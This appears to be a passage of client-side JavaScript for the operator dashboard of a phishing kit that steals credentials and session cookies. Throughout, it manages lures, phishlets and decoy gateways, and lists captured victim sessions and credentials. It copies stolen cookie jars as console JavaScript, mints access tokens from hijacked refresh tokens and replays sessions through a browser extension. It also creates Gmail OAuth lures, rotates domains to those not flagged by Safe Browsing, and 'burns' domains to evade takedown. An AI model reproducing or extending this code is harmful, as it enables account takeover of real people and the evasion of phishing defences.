      input.scrollIntoView({ block: 'nearest' });
      input.focus();
      return input;
    }
    function wireFrame() {
      const frame = $('#gwPreviewFrame');
      if (!frame) return;
      let doc = null;
      const attach = () => {
        try { doc = frame.contentDocument; } catch (e) { doc = null; }
        // A refresh, or a decoy whose own timer redirected it, leaves us without
        // a same-origin document: mark the frame and let the click path re-render.
        $('#gwFrame').classList.toggle('dead', !doc);
        if (!doc || !doc.body || doc.body.dataset.gwWired) return;
        doc.body.dataset.gwWired = '1';
        doc.addEventListener('click', (ev) => {
          ev.preventDefault();
          let el = ev.target;
          while (el && el !== doc.body && !(el.textContent || '').trim()) el = el.parentElement;
          if (!el || el === doc.body) return;
          // Descend while the block is still much longer than a phrase, so a click
          // on a wrapped card never yields the whole page as "the text".
          while (el.children.length === 1 && (el.textContent || '').trim().length > 140) el = el.firstElementChild;
          slotForText(el.textContent);
          window.__lastOuter = (el.outerHTML || '').slice(0, 220);
          window.__codes = [].slice.call(String(el.textContent || '')).slice(0, 40).map(function (c) { return c.charCodeAt(0); }).join(',');
        }, true);
      };
      attach();
      frame.addEventListener('load', attach);
    }
    const pvBtn = $('#gwPreview');
    if (pvBtn) pvBtn.addEventListener('click', async function () {
      const d = gwDraft();
      const w = window.open('', '_blank');
      try {
        const html = await api('/api/gateway/preview/' + encodeURIComponent(g.id), {
          method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(d)
        });
        if (w) { w.document.write(typeof html === 'string' ? html : JSON.stringify(html)); w.document.close(); }
      } catch (e) { if (w) w.close(); toast('Preview failed', 'bad', e.message); }
    });
    setTimeout(wireFrame, 60);
    setTimeout(function () { renderPreview(); }, 80);
    $('#gwSave').addEventListener('click', async function () {
      try {
        const d = gwDraft();
        await api('/api/gateway/' + encodeURIComponent(g.id), {
          method: 'POST', headers: { 'content-type': 'application/json' },
          body: JSON.stringify({
            name: $('#gwEName').value, html: d.html, vars: d.vars, destMode: $('#gwEMode').value,
            destUrl: $('#gwEUrl').value, ttlMs: (Number($('#gwETtl').value) || 5) * 60000,
            theme: $('#gwETheme').value, locale: $('#gwELocale').value, filename: $('#gwEFile').value,
            active: $('#gwEActive').checked, reauth: $('#gwEReauth').checked
          })
        });
        closeModal(); toast('Saved', 'ok');
        await refreshGateways(); lastSig = ''; render(true);
      } catch (e) { toast('Save failed', 'bad', e.message); }
    });
    $('#gwMoveBtn').addEventListener('click', function () {
      var host = prompt('New host for this gateway (DNS + cert are attempted automatically):', g.host);
      if (!host) return;
      api('/api/gateway/' + encodeURIComponent(g.id) + '/move', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ host: host }) })
        .then(function (r) { toast('Moved', 'ok', (r.notes || []).join(' · ')); return refreshGateways(); })
        .then(function () { closeModal(); lastSig = ''; render(true); })
        .catch(function (e) { toast('Move failed', 'bad', e.message); });
    });
    $('#gwDelBtn').addEventListener('click', function () {
      confirmModal('Delete gateway?', 'The page and its host stop serving. DNS records are left in place.', async function () {
        try { await api('/api/gateway/' + encodeURIComponent(g.id) + '/delete', { method: 'POST' }); closeModal(); toast('Deleted', 'ok'); await refreshGateways(); lastSig = ''; render(true); }
        catch (e) { toast('Delete failed', 'bad', e.message); }
      });
    });
  }

  function templatesModal() {
    if (!S.builtinsReady) { refreshBuiltins().then(function () { if (S.builtins.length) templatesModal(); }); }
    var builtinHtml = '';
    if (S.builtins.length) {
      builtinHtml = '<div class="sec-h" style="margin-top:16px">Built-in set</div>' +
        S.builtins.map(function (b) {
          return '<div style="display:flex;gap:8px;align-items:center;padding:6px 0;border-bottom:1px solid var(--line)">' +
            '<div style="flex:1"><b>' + escx(b.name) + '</b><div class="tiny dim">' + escx(b.tag) + '</div></div>' +
            (b.imported ? '<span class="tiny dim">Added</span>' : '<button class="btn sm" data-tpl-builtin="' + escx(b.id) + '">' + ic('plus', 12) + 'Add</button>') +
            '</div>';
        }).join('');
    }
    modal('<h3>Lure templates</h3><div class="desc">Saved pages you can start a gateway from. Paste the HTML LureForge gives you, or add a built-in.</div>' +
      '<div class="field" style="margin-bottom:10px"><label>name</label><input id="tplName" placeholder="OneDrive — invoice"></div>' +
      '<div class="field" style="margin-bottom:10px"><label>HTML</label><textarea id="tplHtml" rows="8" class="mono" style="width:100%" placeholder="<!DOCTYPE html>…"></textarea></div>' +
      '<button class="btn" id="tplAdd">' + ic('plus', 14) + 'Add template</button>' + builtinHtml +
      '<div class="sec-h" style="margin-top:16px">Saved</div>' +
      ((S.templates || []).length ? (S.templates || []).map(function (t) {
        return '<div style="display:flex;gap:8px;align-items:center;padding:6px 0;border-bottom:1px solid var(--line)"><b style="flex:1">' + escx(t.name) + '</b><span class="tiny dim">' + Math.round((t.bytes || 0) / 1024) + ' KB</span><button class="btn danger sm" data-tpl-del="' + escx(t.id) + '">' + ic('trash', 12) + '</button></div>';
      }).join('') : '<span class="dim tiny">none</span>') +
      '<div class="row" style="margin-top:14px"><button class="btn ghost" data-close>Close</button></div>');
    $('#tplAdd').addEventListener('click', async function () {
      try {
        await api('/api/templates/new', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ name: $('#tplName').value, html: $('#tplHtml').value }) });
        toast('Template saved', 'ok'); await refreshTemplates(); lastSig = ''; render(true); templatesModal();
      } catch (e) { toast('Save failed', 'bad', e.message); }
    });
    document.querySelectorAll('[data-tpl-builtin]').forEach(function (btn) {
      btn.addEventListener('click', async function () {
        btn.disabled = true;
        try {
          await api('/api/templates/builtin/import', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ ids: [btn.dataset.tplBuiltin] }) });
          toast('Built-in added', 'ok');
          await Promise.all([refreshTemplates(), refreshBuiltins()]);
          lastSig = ''; render(true); templatesModal();
        } catch (e) { btn.disabled = false; toast('Add failed', 'bad', e.message); }
      });
    });
  }

  function confirmModal(title, desc, fn) {    modal('<h3>' + escx(title) + '</h3><div class="desc">' + escx(desc) + '</div><div class="row"><button class="btn ghost" data-close>Cancel</button><button class="btn danger" id="mYes">Confirm</button></div>');
    $('#mYes').addEventListener('click', function () { closeModal(); fn(); });
  }

  // ---------------------------------------------------------------- live
  async function copyJarJs(id) {
    try {
      var r = await api('/api/session/' + encodeURIComponent(id) + '/jar.js', { method: 'POST' });
      await navigator.clipboard.writeText(r.content);
      toast('Cookie JS copied', 'ok', r.cookieCount + ' cookie(s) — paste on the sign-in page console, then reload');
    } catch (e) { toast('Copy failed', 'bad', e.message); }
  }
  async function mintToken(id) {
    try {
      var r = await api('/api/session/' + encodeURIComponent(id) + '/refresh-token', { method: 'POST' });
      await navigator.clipboard.writeText(r.accessToken);
      toast('Access token minted', 'ok', 'tenant ' + r.tenant + ' · expires in ' + Math.round((r.expiresIn || 0) / 60) + ' min — copied');
      lastSig = ''; render(true);
    } catch (e) { toast('Token exchange failed', 'bad', e.message); }
  }
  async function openLive(id) {
    // A browser tab can never carry a jar: an injector page can only set cookies
    // on our own host, so a plain tab always lands on the wrapper. Both real-site
    // modes therefore hand off to something that CAN set them.
    if (BOOT.sbMode === 'origin') return openBrowser(id, 'origin');
    if (BOOT.sbMode === 'ext') return replayViaExtension(id);
    // One synchronous GET: it mints the link, sets the jar and 302s the new tab
    // into the injector. Doing it in one click-gesture navigation means popup
    // blockers keep the tab (the old await-then-open lost the gesture and the
    // tab sometimes never appeared) and noreferrer keeps the dashboard
    // Referer out of the silent authorize.
    var sess = (S.sessions || []).filter(function (s) { return s.id === id; })[0] || {};
    var w = window.open('/api/live/' + encodeURIComponent(id) + '?redirect=1', '_blank', 'noreferrer');
    if (w) toast('Opening live session', 'ok', sess.user || sess.host || 'session');
    else toast('Popup blocked', 'warn', 'allow popups for the dashboard, then retry');
    // The session row is minted server-side a moment later; refresh so it shows.
    setTimeout(function () { refreshSessions().then(function () { lastSig = ''; render(true); }); }, 1200);
  }
  async function copyLive(id) {
    // In extension mode a copied link is the /rt page: any browser that has the
    // extension opens it, hands the jar over and navigates. In the other modes it
    // is the injector, which only works on our own host.
    if (BOOT.sbMode === 'ext') {
      try {
        var t = await api('/api/replay-ticket/' + encodeURIComponent(id), { method: 'POST' });
        if (!t.ticket) throw new Error(t.error || 'no ticket');
        var link = location.origin + t.link;
        var c = copy(link, 'Replay link copied');
        toast(c ? 'Paste it in the browser with the extension' : 'Clipboard blocked - copy from the box',
          c ? 'ok' : 'warn', (t.url || '') + ' - ' + (BOOT.replayTtlMin || 15) + ' min');
        await refreshSessions(); lastSig = ''; render(true);
      } catch (e) { toast('Copy replay link failed', 'bad', e.message); }
      return;
    }
    try {
      // The minted URL is the injector itself (single-use, ~10 min). Pasting it
      // in a container tab plants the jar there and carries no dashboard
      // Referer, so the target's silent authorize is not blocked.
      var r = await api('/api/live/' + encodeURIComponent(id) + '?copy=1', { method: 'POST' });
      var copied = copy(r.url, BOOT.sbMode === 'origin' ? 'Wrapper link copied' : 'Live link copied');
      toast(copied ? 'Paste it in the container you want' : 'Clipboard blocked - select it from the box',
        copied ? 'ok' : 'warn',
        (BOOT.sbMode === 'origin' ? 'wrapper (the real site needs the isolated browser) - ' : '')
        + (r.cookieCount || 0) + ' cookies, valid ' + Math.round((r.expiresInMs || 0) / 1000) + 's');
      await refreshSessions();
      lastSig = ''; render(true);
    } catch (e) { toast('Copy live link failed', 'bad', e.message); }
  }
  async function refreshCookies(id) {
    try {
      toast('Refreshing cookies…', 'ok', String(id).slice(0, 8));
      var r = await api('/api/refresh/' + encodeURIComponent(id), { method: 'POST' });
      toast(r.ok ? 'Cookies refreshed' : 'Refresh answered ' + r.status, r.ok ? 'ok' : 'warn', '+' + (r.added || 0) + ' cookie(s)');
      await refreshSessions();
      if (S.drawer === id) openSession(id);
      lastSig = ''; render(true);
    } catch (e) { toast('Refresh failed', 'bad', e.message); }
  }
  async function setReplayMode(mode) {
    try {
      var r = await api('/api/sb-mode', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ mode: mode }) });
      BOOT.sbMode = r.mode;
      paintMode();
      lastSig = '';
      render(true);
      toast('Replay opens on ' + (r.mode === 'proxy' ? 'the wrapper' : (r.mode === 'ext' ? 'the real site, in your browser' : 'the real site, isolated')), 'ok');
    } catch (e) { toast('Could not switch replay target', 'bad', e.message); }
  }

  function paintMode() {    $$('#modeBtn button').forEach(function (b) { b.classList.toggle('on', b.dataset.mode === (BOOT.sbMode || 'proxy')); });
  }

  // Hand the jar to the extension: it plants the cookies in the operator's own
  // browser and opens the app there - no noVNC, no second browser profile, and
  // the operator's own session (MSAL, service workers, extensions) comes along.
  async function replayViaExtension(id, ticket) {
    if (!BOOT.extId) {
      toast('No extension paired', 'warn', 'open the dashboard once with ?ext=<extension id>');
      return openBrowser(id, 'origin');
    }
    if (!(window.chrome && chrome.runtime && chrome.runtime.id)) {
      toast('Sable Replay extension not installed', 'warn', 'opening the isolated browser instead');
      return openBrowser(id, 'origin');
    }
    try {
      var t = ticket;
      if (!t) {
        var r = await api('/api/replay-ticket/' + encodeURIComponent(id), { method: 'POST' });
        if (!r.ticket) throw new Error(r.error || 'no ticket');
        t = r.ticket;
      }
      var res = await new Promise(function (resolve) {
        chrome.runtime.sendMessage(BOOT.extId, { type: 'sable-replay', ticket: t, api: location.origin },
          function (x) { resolve(x || { ok: false, error: chrome.runtime.lastError && chrome.runtime.lastError.message }); });
      });
      if (!res || !res.ok) throw new Error((res && res.error) || 'extension refused');
      toast('Replayed in your browser', 'ok', res.planted + ' cookie(s)' + (res.failed.length ? ', ' + res.failed.length + ' failed' : ''));
      refreshSessions().then(function () { lastSig = ''; render(true); });
    } catch (e) {
      toast('Extension replay failed', 'bad', e.message);
      return openBrowser(id, 'origin');
    }
  }

  async function openBrowser(id, mode) {
    try {
      toast(mode === 'origin' ? 'Starting browser on the real site…' : 'Starting isolated browser…', 'ok', String(id).slice(0, 8));
      var q = mode ? '?mode=' + encodeURIComponent(mode) : '';
      var r = await api('/api/session-browser/' + encodeURIComponent(id) + q, { method: 'POST' });
      window.open(r.viewer, '_blank', 'noreferrer');
      toast('Isolated browser ready', 'ok', (r.mode === 'origin' ? 'real site ' : 'wrapper ') + (r.targetUrl || ''));
    } catch (e) { toast('Isolated browser failed', 'bad', e.message); }
  }
  async function pollAutoplay() {
    if (!S.autoplay || S.paused) return;
    try {
      var q = $('#quietIn') ? $('#quietIn').value : 15;
      var fresh = await api('/autoplay.json?viewer=' + encodeURIComponent(S.viewer) + '&ready=1&quiet=' + q);
      fresh.forEach(function (s) { toast('READY ' + (s.host || String(s.id).slice(0, 8)), 'ok', 'opening live [' + S.viewer + ']'); window.open('/api/live/' + encodeURIComponent(s.id) + '?redirect=1', '_blank', 'noreferrer'); });
    } catch (e) { /* */ }
  }

  // ---------------------------------------------------------------- data
  async function refreshSessions() { try { S.sessions = await api('/api/sessions.json'); } catch (e) {} }
  async function refreshStatus() { try { S.status = (await api('/api/status.json')).status; } catch (e) {} }
  async function refreshLures() { try { S.lures = await api('/api/lures.json'); } catch (e) {} }
  async function refreshGateways() { try { S.gateways = await api('/api/gateways.json'); } catch (e) {} }
  async function refreshTemplates() { try { S.templates = await api('/api/templates.json'); } catch (e) {} }
  async function refreshBuiltins() { try { S.builtins = (await api('/api/templates/builtin.json')).templates; } catch (e) { S.builtins = []; } S.builtinsReady = true; }
  async function refreshLogs() { try { S.logs = await api('/api/logs.json?limit=200'); } catch (e) {} }
  async function refreshCerts() { try { S.certs = await api('/api/certs.json'); } catch (e) {} }
  async function refreshPhishlets() { try { S.phishlets = await api('/api/phishlets.json'); } catch (e) {} }
  async function refreshDc() { try { S.dc = await api('/api/dc.json'); } catch (e) {} }
  async function refreshClaims() { try { S.claims = await api('/api/claims.json'); } catch (e) {} }
  async function refreshBurn() { try { S.burn = await api('/api/burn.json'); } catch (e) {} }
  async function refreshTelegram() { try { S.tg = await api('/api/admin/telegram/status'); } catch (e) { S.tg = { chatId: '', token: '', source: 'none' }; } }
  async function bootstrapData() {
    await Promise.all([refreshSessions(), refreshStatus(), refreshLures(), refreshPhishlets(), refreshCerts(), refreshDc(), refreshLogs(), refreshClaims(), refreshBurn(), refreshTelegram()]);
    render();
  }
  var tickN = 0;
  async function tick() {
    if (S.paused || S.ticking) return;
    S.ticking = true;
    tickN++;
    try {
      await refreshSessions(); await refreshStatus();
      // BOOT.paused is what the Overview toggle/pill read; keep it on the
      // server's state so a pause from another tab shows up here too.
      if (S.status) BOOT.paused = !!(S.status.paused && S.status.paused.paused);
      if (S.view !== 'live') await refreshBurn();
      if (S.view === 'sessions' || S.view === 'overview' || S.view === 'burn') {
        // The Overview shows active lures and the activity feed; both were only
        // loaded at boot, so the panel sat frozen on stale data.
        if (S.view === 'overview') {
          await refreshLures();
          if (tickN % 4 === 1) await refreshLogs();
        }
        render(); paintAges();
      } else renderChrome();
      if (S.view === 'logs' && $('#logFollow') && $('#logFollow').checked) { await refreshLogs(); repaint(); }
      if (S.view === 'live') { await refreshClaims(); renderClaims(); }
    } finally { S.ticking = false; }
  }

  // ---------------------------------------------------------------- cmdk
  var cmdkItems = [];
  function buildCmdk() {
    var items = NAV.map(function (n) { return { grp: 'Go to', label: n.label, icon: n.icon, run: function () { location.hash = '#/' + n.id; } }; });
    items.push({ grp: 'Actions', label: 'Mint a new lure', icon: 'plus', run: mintModal });
    items.push({ grp: 'Actions', label: (S.autoplay ? 'Disarm' : 'Arm') + ' AUTO-LIVE', icon: 'live', run: function () { S.autoplay = !S.autoplay; localStorage.setItem('autoplay', S.autoplay ? '1' : '0'); toast(S.autoplay ? 'AUTO-LIVE armed' : 'AUTO-LIVE off'); render(); } });
    items.push({ grp: 'Actions', label: 'Toggle ' + (document.documentElement.getAttribute('data-theme') === 'light' ? 'dark' : 'light') + ' theme', icon: 'moon', run: function () { setTheme(document.documentElement.getAttribute('data-theme') === 'light' ? 'dark' : 'light'); renderChrome(); } });
    items.push({ grp: 'Actions', label: 'Refresh data', icon: 'refresh', run: bootstrapData });
    items.push({ grp: 'Domains', label: 'Open Domains', icon: 'globe', run: function () { location.hash = '#/domains'; } });
    items.push({ grp: 'Domains', label: 'Domain health check', icon: 'shield', run: healthModal });
    items.push({ grp: 'Domains', label: 'Rotate domain', icon: 'refresh', run: rotateModal });
    items.push({ grp: 'Domains', label: 'Remove a domain', icon: 'trash', run: function () { location.hash = '#/domains'; } });
    items.push({ grp: 'Domains', label: 'Suggest a clean domain', icon: 'search', run: suggestModal });
    items.push({ grp: 'Burn', label: (S.burn && S.burn.active ? 'Stop burning' : 'Burn the apex'), icon: 'bolt', run: function () { location.hash = '#/burn'; } });
    items.push({ grp: 'Burn', label: 'Rotate to a fresh apex', icon: 'refresh', run: rotateModal });
    S.sessions.slice().sort(function (a, b) { return b.last_seen - a.last_seen; }).slice(0, 40).forEach(function (s) {
      items.push({ grp: 'Sessions', label: (s.user || s.host || s.ip || s.short), icon: 'sessions', hint: s.ready ? 'READY' : s.hasCreds ? 'creds' : '', run: function () { openSession(s.id); } });
    });
    cmdkItems = items;
  }
  function openCmdk() { buildCmdk(); $('#cmdk').classList.add('open'); $('#cmdkInput').value = ''; renderCmdk(''); $('#cmdkInput').focus(); }
  function renderCmdk(q) {
    q = q.toLowerCase();
    var res = cmdkItems.filter(function (i) { return !q || i.label.toLowerCase().indexOf(q) >= 0 || i.grp.toLowerCase().indexOf(q) >= 0; }).slice(0, 40);
    var last = '', html = '';
    res.forEach(function (i, idx) {
      if (i.grp !== last) { html += '<div class="grp">' + escx(i.grp) + '</div>'; last = i.grp; }
      html += '<div class="item' + (idx === 0 ? ' active' : '') + '" data-idx="' + cmdkItems.indexOf(i) + '">' + ic(i.icon, 16) + '<span>' + escx(i.label) + '</span>' + (i.hint ? '<span class="hint badge' + (i.hint === 'READY' ? ' ready' : '') + '">' + escx(i.hint) + '</span>' : '') + '</div>';
    });
    $('#cmdkRes').innerHTML = html || '<div class="dim tiny" style="padding:14px">No matches</div>';
  }
  function runCmdk(el) { var i = cmdkItems[Number(el.getAttribute('data-idx'))]; if (i) { $('#cmdk').classList.remove('open'); i.run(); } }

  // ---------------------------------------------------------------- events
  document.addEventListener('click', function (ev) {
    var t = ev.target;
    if (t.id === 'cmdk') return $('#cmdk').classList.remove('open');
    var cm = t.closest && t.closest('.cmdk .item'); if (cm) return runCmdk(cm);
    if (t.closest && t.closest('[data-close]')) return closeModal();
    if (t.closest && t.closest('#drawerClose')) return closeDrawer();
    if (t.id === 'scrim') { closeDrawer(); closeSidebar(); return; }
    if (t.id === 'modal') return closeModal();
    var tab = t.closest && t.closest('[data-tab]'); if (tab && S.drawer) { S.tab = tab.dataset.tab; openSession(S.drawer); return; }
    var nv = t.closest && t.closest('[data-nav]'); if (nv && window.innerWidth <= 900) closeSidebar();
    var go = t.closest && t.closest('[data-go]'); if (go) { if (window.innerWidth <= 900) closeSidebar(); location.hash = '#/' + go.dataset.go; return; }
    var refreshBtn = t.closest && t.closest('[data-refresh]'); if (refreshBtn) { ev.preventDefault(); return refreshCookies(refreshBtn.dataset.refresh); }
    var copyLiveBtn = t.closest && t.closest('[data-copy-live]'); if (copyLiveBtn) { ev.preventDefault(); return copyLive(copyLiveBtn.dataset.copyLive); }
    var copyExt = t.closest && t.closest('[data-copy-ext]');
    if (copyExt) { ev.preventDefault(); return copy(copyExt.dataset.copyExt === 'id' ? (BOOT.extId || '') : (BOOT.extKey || ''), 'Copied'); }
    var live = t.closest && t.closest('[data-live]'); if (live) { ev.preventDefault(); return openLive(live.dataset.live); }
    var jarJs = t.closest && t.closest('[data-jar-js]'); if (jarJs) { ev.preventDefault(); return copyJarJs(jarJs.dataset.jarJs); }
    var tokBtn = t.closest && t.closest('[data-token]'); if (tokBtn) { ev.preventDefault(); return mintToken(tokBtn.dataset.token); }
    var modeBtn = t.closest && t.closest('#modeBtn button');
    if (modeBtn) { ev.preventDefault(); return setReplayMode(modeBtn.dataset.mode); }
    var sbb = t.closest && t.closest('[data-sb]'); if (sbb) { ev.preventDefault(); return openBrowser(sbb.dataset.sb, 'proxy'); }
    var sbo = t.closest && t.closest('[data-sb-origin]'); if (sbo) { ev.preventDefault(); return openBrowser(sbo.dataset.sbOrigin, 'origin'); }
    var doc = t.closest && t.closest('[data-doctor]'); if (doc) { ev.preventDefault(); return healthModal(); }
    var rot = t.closest && t.closest('[data-rotate]'); if (rot) { ev.preventDefault(); return rotateModal(); }
    var burnBtn = t.closest && t.closest('[data-burn]'); if (burnBtn) {
      ev.preventDefault();
      return confirmModal('Burn the apex?', 'Every open lure is revoked and new visitors are decoyed while in-flight logins finish. Captured sessions are kept. Rotate to a fresh apex when drained.', async function () {
        try {
          var r = await api('/api/burn/start', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({}) });
          toast('Burned — ' + r.revoked + ' lure(s) revoked', 'bad', 'drain ' + fmtDur(r.secondsLeft));
          await refreshBurn(); await refreshLures(); render(true);
        } catch (e) { toast('Burn failed', 'bad', e.message); }
      });
    }
    var unburnBtn = t.closest && t.closest('[data-unburn]'); if (unburnBtn) {
      ev.preventDefault();
      return confirmModal('Stop burning?', 'New visitors are admitted again on the current apex. Revoked lures stay revoked — mint a new one to hand out.', async function () {
        try { await api('/api/burn/end', { method: 'POST' }); toast('Burn cleared', 'ok'); await refreshBurn(); render(true); }
        catch (e) { toast('Failed', 'bad', e.message); }
      });
    }
    var rmv = t.closest && t.closest('[data-domain-remove]'); if (rmv) { ev.preventDefault(); return removeModal(rmv.dataset.domainRemove); }
    if (t.closest && t.closest('#reloadDomains')) { S.domains = null; loadDomains().then(repaint); return; }
    var dorem = t.closest && t.closest('[data-do-remove]'); if (dorem) {
      ev.preventDefault();
      var ids = $$('[data-rec]').filter(function (c) { return c.checked; }).map(function (c) { return c.dataset.rec; });
      var zd = $('#rmZone') && $('#rmZone').checked; var zone = S.rmZone;
      if (!ids.length && !zd) return toast('Nothing selected', 'warn');
      return confirmModal('Remove from ' + zone + '?', ids.length + ' record(s)' + (zd ? ' + the Cloudflare zone' : '') + ' will be deleted.', function () {
        api('/api/domain/remove', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ zone: zone, ids: ids, zoneDrop: !!zd }) })
          .then(function (r) { toast('Removed ' + r.removed + ' record(s)', 'ok'); closeModal(); loadDomains().then(repaint); })
          .catch(function (e) { toast('Remove failed', 'bad', e.message); });
      });
    }
    var dorot = t.closest && t.closest('[data-do-rotate]'); if (dorot) {
      ev.preventDefault();
      var dom = (($('#rotDom') || {}).value || '').trim(); var tok = (($('#rotTok') || {}).value || '').trim();
      if (!dom) return toast('Enter a domain', 'warn');
      dorot.disabled = true; dorot.innerHTML = ic('refresh', 14) + 'Rotating…';
      return api('/api/domain/rotate', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ domain: dom, cfToken: tok }) })
        .then(function (r) { toast('Rotated to ' + r.domain, 'ok', 'restart the service to apply'); closeModal(); S.domains = null; loadDomains().then(repaint); })
        .catch(function (e) { toast('Rotate failed', 'bad', e.message); dorot.disabled = false; });
    }
    var sg = t.closest && t.closest('[data-suggest]'); if (sg) { ev.preventDefault(); return suggestModal(); }
    var dosg = t.closest && t.closest('[data-do-suggest]'); if (dosg) {
      ev.preventDefault();
      var base = (($('#sgBase') || {}).value || '').trim(); if (!base) return;
      var b = $('#sgBody'); if (b) b.innerHTML = '<span class="dim tiny">checking Safe Browsing + DNS…</span>';
      return api('/api/domain/suggest', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ base: base }) })
        .then(function (r) {
          var rows = (r.candidates || []).map(function (c) {
            var st = c.sb.danger ? '<span class="badge bad">flagged</span>' : (c.registered ? '<span class="badge">registered</span>' : '<span class="badge ok">available</span>');
            return '<div style="display:flex;gap:8px;align-items:center;padding:6px 0;border-bottom:1px solid var(--line)"><span class="mono">' + escx(c.host) + '</span><span style="flex:1"></span>' + st + '<button class="btn sm ghost" data-use-domain="' + escx(c.host) + '">Use →</button></div>';
          }).join('');
          var b2 = $('#sgBody'); if (b2) b2.innerHTML = rows || '<span class="dim">none</span>';
        })
        .catch(function (e) { var b3 = $('#sgBody'); if (b3) b3.innerHTML = '<div class="warnline">' + escx(e.message) + '</div>'; });
    }
    var use = t.closest && t.closest('[data-use-domain]'); if (use) { ev.preventDefault(); return rotateModal(use.dataset.useDomain); }
    var cp = t.closest && t.closest('[data-copy]'); if (cp) { ev.preventDefault(); return copy(cp.dataset.copy, 'Copied'); }
    if (t.closest && t.closest('#oacSave')) {
      return api('/api/oauth/config', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ google: { clientId: ($('#oacId') || {}).value || '', clientSecret: ($('#oacSecret') || {}).value || '' } }) })
        .then(function () { toast('Client saved', 'ok'); if ($('#oacSecret')) $('#oacSecret').value = ''; return refreshDc(); })
        .then(repaint).catch(function (e) { toast('Save failed', 'bad', e.message); });
    }
    if (t.closest && t.closest('#oacMint')) {
      return api('/api/oauth/begin', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({}) })
        .then(function (r) { copy(r.url, 'Gmail lure copied'); toast('Gmail lure created', 'ok'); return refreshDc(); })
        .then(repaint).catch(function (e) { toast('Mint failed', 'bad', e.message); });
    }
    var rv = t.closest && t.closest('[data-reveal]'); if (rv) { var sp = rv.parentElement.querySelector('[data-secret]'); if (rv.dataset.shown === '1') { sp.textContent = '••••••••'; rv.dataset.shown = ''; rv.textContent = 'show'; } else { sp.textContent = rv.dataset.reveal; rv.dataset.shown = '1'; rv.textContent = 'hide'; } return; }
    var rev = t.closest && t.closest('[data-revoke]'); if (rev) { ev.preventDefault(); return confirmModal('Revoke lure?', 'New victims using it will get the decoy.', async function () { try { await api('/api/lure/revoke', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ token: rev.dataset.revoke }) }); toast('Lure revoked', 'ok'); await refreshLures(); render(); } catch (e) { toast('Revoke failed', 'bad'); } }); }
    // bulk selection: tick boxes do not open the drawer
    var cb = t.closest && t.closest('input[data-sel]');
    if (cb) {
      ev.stopPropagation();
      if (cb.checked) S.sel.add(cb.dataset.sel); else S.sel.delete(cb.dataset.sel);
      paintBulk();
      return;
    }
    if (t.id === 'selAll') {
      var ids = filtered().map(function (s) { return s.id; });
      if (t.checked) ids.forEach(function (i) { S.sel.add(i); }); else S.sel.clear();
      $$('[data-sel]').forEach(function (i) { i.checked = t.checked; });
      paintBulk();
      return;
    }
    var bnone = t.closest && t.closest('[data-bulk-none]');
    if (bnone) { ev.preventDefault(); S.sel.clear(); $$('[data-sel]').forEach(function (i) { i.checked = false; }); var sa = $('#selAll'); if (sa) sa.checked = false; paintBulk(); return; }
    var bclear = t.closest && t.closest('[data-bulk-clear]');
    if (bclear) {
      ev.preventDefault();
      var cids = Array.from(S.sel);
      return confirmModal('Clear cookies on ' + cids.length + ' session(s)?', 'Their jars are deleted. Sessions and credentials stay.', async function () {
        var n = 0;
        for (var i = 0; i < cids.length; i++) {
          try { await api('/api/session/' + encodeURIComponent(cids[i]) + '/clear-cookies', { method: 'POST' }); n++; } catch (e) { /* next */ }
        }
        toast('Cookies cleared', 'ok', n + ' session(s)');
        S.sel.clear(); await refreshSessions(); lastSig = ''; render(true);
      });
    }
    var bdel = t.closest && t.closest('[data-bulk-del]');
    if (bdel) {
      ev.preventDefault();
      var dids = Array.from(S.sel);
      return confirmModal('Delete ' + dids.length + ' session(s)?', 'Sessions, credentials and jars are removed.', async function () {
        var n = 0;
        for (var i = 0; i < dids.length; i++) {
          try { await api('/api/session/' + encodeURIComponent(dids[i]) + '/delete', { method: 'POST' }); n++; } catch (e) { /* next */ }
        }
        toast('Sessions deleted', 'ok', n + ' session(s)');
        S.sel.clear(); await refreshSessions(); lastSig = ''; render(true);
      });
    }
    var pt = t.closest && t.closest('[data-pause-toggle]'); if (pt) {
      ev.preventDefault();
      var goPause = !BOOT.paused;
      return confirmModal(goPause ? 'Pause the apex?' : 'Resume the apex?',
        goPause
          ? 'New visitors get a "back shortly" page. Replays and logins already in progress keep working. Nothing is captured while paused.'
          : 'New visitors reach the real sign-in page again.',
        async function () {
          try {
            await api(goPause ? '/api/pause' : '/api/resume', { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{}' });
            BOOT.paused = goPause; lastSig = ''; render(true);
            toast(goPause ? 'Paused' : 'Resumed', 'ok');
          } catch (e) { toast(goPause ? 'Pause failed' : 'Resume failed', 'bad', e.message); }
        });
    }
    var gwNew = t.closest && t.closest('[data-gw-new]'); if (gwNew) { ev.preventDefault(); return gwNewModal(); }
    var gwEdit = t.closest && t.closest('[data-gw-edit]'); if (gwEdit) {
      ev.preventDefault();
      var g = (S.gateways || []).filter(function (x) { return x.id === gwEdit.dataset.gwEdit; })[0];
      return g ? gwEditModal(g) : toast('Gateway not found', 'bad');
    }
    var tplBtn = t.closest && t.closest('[data-templates]'); if (tplBtn) { ev.preventDefault(); return templatesModal(); }
    var tplDel = t.closest && t.closest('[data-tpl-del]'); if (tplDel) {
      ev.preventDefault();
      return api('/api/template/' + encodeURIComponent(tplDel.dataset.tplDel) + '/delete', { method: 'POST' })
        .then(refreshTemplates).then(function () { lastSig = ''; render(true); templatesModal(); })
        .catch(function (e) { toast('Delete failed', 'bad', e.message); });
    }
    var cl = t.closest && t.closest('[data-clear-lures]'); if (cl) {
      ev.preventDefault();
      return confirmModal('Clear all lures?', 'Every open lure link stops working immediately. Gateways are unaffected (their token is minted on click). Sessions and jars are untouched.', async function () {
        try {
          var r = await api('/api/lures/clear', { method: 'POST' });
          toast('Lures cleared', 'ok', (r.revoked || 0) + ' revoked');
          S.lures = []; await refreshLures(); lastSig = ''; render(true);
        } catch (e) { toast('Clear failed', 'bad', e.message); }
      });
    }
